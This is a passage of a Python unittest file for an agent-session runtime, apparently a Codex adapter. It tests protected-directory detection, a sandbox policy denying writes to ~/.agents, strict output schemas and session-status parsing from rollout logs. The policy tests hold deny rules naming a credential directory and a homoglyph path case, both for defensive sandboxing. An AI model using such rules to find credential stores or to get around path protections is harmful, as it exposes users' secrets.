        for d in ("sub/.codex", "a/b/.agents", "c/.agentſ"):
            self.assertIn(d, got)
        self.assertNotIn("node_modules", got)
        self.assertNotIn(".git/", got)

    def test_its_user_level_skills_are_no_sandboxs_to_write(self):
        """review S1: ~/.agents loads for every session of the user's"""
        import policy
        self.assertIn(str(pathlib.Path.home() / ".agents"), runtime_ports.user_controls()[0])
        pol = policy.policy("p", {"name": "p", "paths": {"workspace": str(self.tmp / "p")}}, {"projects": {}})
        self.assertIn(pathlib.Path.home() / ".agents", pol["deny_write"])
        self.assertIn(str(pathlib.Path.home() / ".codex"), [str(p) for p in pol["credentials"]],
                      "its home denied whole, declared by its adapter")

    def test_a_broken_adapter_is_left_out_and_said(self):
        import io
        from contextlib import redirect_stderr
        real = runtime_ports._module

        def broken(name):
            if name == "acp":
                raise RuntimeError("boom")
            return real(name)
        err = io.StringIO()
        with mock.patch.object(runtime_ports, "_module", broken), redirect_stderr(err):
            got = runtime_ports.protected_runtimes()
        self.assertIn("codex", got)
        self.assertIn("acp", err.getvalue())


class OutputSchema(unittest.TestCase):
    """A strict schema goes with --output-schema once the version's completion-schemas check passed; any other into the
    prompt."""
    STRICT = {"type": "object", "additionalProperties": False, "required": ["a", "b"],
              "properties": {"a": {"type": "string"}, "b": {"type": "array", "items": {
                  "type": "object", "additionalProperties": False, "required": ["c"], "properties": {"c": {"type": "integer"}}}}}}

    def test_what_strict_means(self):
        self.assertTrue(runtime_codex.strict(self.STRICT))
        open_ = json.loads(json.dumps(self.STRICT))
        del open_["additionalProperties"]
        self.assertFalse(runtime_codex.strict(open_), "an object left open")
        part = json.loads(json.dumps(self.STRICT))
        part["required"] = ["a"]
        self.assertFalse(runtime_codex.strict(part), "a property not required")
        nested = json.loads(json.dumps(self.STRICT))
        nested["properties"]["a"]["maxLength"] = 9
        self.assertFalse(runtime_codex.strict(nested), "a keyword strict mode refuses, anywhere")
        self.assertFalse(runtime_codex.strict(None))

    def test_the_platforms_strict_schemas(self):
        got = {f.name for f in sorted((ROOT / "contracts" / "llm").glob("*.schema.json"))
               if runtime_codex.strict(json.loads(f.read_text()))}
        self.assertTrue({"first-look.schema.json", "mailbox-route.schema.json"} <= got, got)

    def test_sent_with_the_flag_only_once_the_check_passed(self):
        with mock.patch.object(runtime_ports, "check_state", return_value="pass"):
            self.assertTrue(runtime_codex.schema_flag(self.STRICT, "0.172.0"))
            self.assertFalse(runtime_codex.schema_flag({"type": "object"}, "0.172.0"))
        for state in ("fail", "unchecked", None):
            with mock.patch.object(runtime_ports, "check_state", return_value=state):
                self.assertFalse(runtime_codex.schema_flag(self.STRICT, "0.172.0"))
        self.assertFalse(runtime_codex.schema_flag(self.STRICT, None))


class SessionState(Home):
    """session_status / session_summary from a session's rollout (M4's format): a turn runs from task_started to
    task_complete or turn_aborted."""
    SID = "0193b0b6-1111-7000-8000-00000000abcd"

    def roll(self, *events, meta=True):
        d = self.home / "sessions" / "2026" / "12" / "01"
        d.mkdir(parents=True, exist_ok=True)
        f = d / f"rollout-2026-12-01T10-00-00-{self.SID}.jsonl"
        lines = [{"type": "session_meta", "payload": {"session_id": self.SID, "cwd": "/x"}}] if meta else []
        lines += [{"type": "event_msg", "payload": e} for e in events]
        f.write_text("\n".join(json.dumps(x) for x in lines) + "\n")
        return f

    def test_no_rollout_is_unknown(self):
        self.assertEqual(runtime_codex.session_status(self.SID), "unknown")
        self.assertIsNone(runtime_codex.session_summary(self.SID))

    def test_a_turn_started_and_not_ended_is_busy(self):
        self.roll({"type": "task_started", "turn_id": "t1"}, {"type": "token_count"})
        self.assertEqual(runtime_codex.session_status(self.SID), "busy")

    def test_an_ended_turn_or_none_yet_is_idle(self):
        self.roll()
        self.assertEqual(runtime_codex.session_status(self.SID), "idle")
        self.roll({"type": "task_started"}, {"type": "turn_aborted", "reason": "interrupted"})
        self.assertEqual(runtime_codex.session_status(self.SID), "idle")
        self.roll({"type": "task_started"}, {"type": "task_complete", "last_agent_message": "done"})
        self.assertEqual(runtime_codex.session_status(self.SID), "idle")

    def test_a_turn_whose_process_went_away_is_not_busy_for_ever(self):
        f = self.roll({"type": "task_started"})
        old = time.time() - runtime_codex.STALE_BUSY_S - 60
        os.utime(f, (old, old))
        self.assertEqual(runtime_codex.session_status(self.SID), "idle")

    @unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root reads a file whatever its mode")
    def test_a_rollout_that_cant_be_read_is_unlisted(self):
        f = self.roll({"type": "task_started"})
        f.chmod(0)
        self.addCleanup(f.chmod, 0o600)
        self.assertEqual(runtime_codex.session_status(self.SID), "unlisted")
        self.assertIsNone(runtime_codex.session_summary(self.SID))

    def test_a_version_whose_check_failed_is_unlisted(self):
        self.roll({"type": "task_started"})
        with mock.patch.object(runtime_ports, "session_version", return_value={"runtime": "codex", "version": "0.172.0"}), \
                mock.patch.object(runtime_ports, "check_state", return_value="fail"):
            self.assertEqual(runtime_codex.session_status(self.SID), "unlisted")

    def test_the_summary_is_the_last_finished_reply_cut_to_its_end(self):
        long = "x" * (runtime_codex.LAST_CHARS + 50) + "END"
        self.roll({"type": "task_started"}, {"type": "task_complete", "last_agent_message": "first"},
                  {"type": "task_started"}, {"type": "task_complete", "last_agent_message": long},
                  {"type": "task_started"})   # a turn running now: the last finished one is still the summary
        got = runtime_codex.session_summary(self.SID)
        self.assertTrue(got.endswith("END"))
        self.assertEqual(len(got), runtime_codex.LAST_CHARS)
        self.assertEqual(runtime_codex.session_status(self.SID), "busy")

    def test_a_long_turn_is_read_back_chunk_by_chunk(self):
        f = self.roll({"type": "task_complete", "last_agent_message": "before"}, {"type": "task_started"})
        with f.open("a") as fh:
            for _ in range(20):
                fh.write(json.dumps({"type": "response_item", "payload": {"text": "y" * 300}}) + "\n")
        with mock.patch.object(runtime_codex, "CHUNK_BYTES", 256):
            self.assertEqual(runtime_codex.session_status(self.SID), "busy")
            self.assertEqual(runtime_codex.session_summary(self.SID), "before")
        with mock.patch.object(runtime_codex, "CHUNK_BYTES", 256), mock.patch.object(runtime_codex, "MAX_BACK_BYTES", 1024):
            self.assertEqual(runtime_codex.session_status(self.SID), "idle", "no further back than the bound")


if __name__ == "__main__":
    unittest.main()
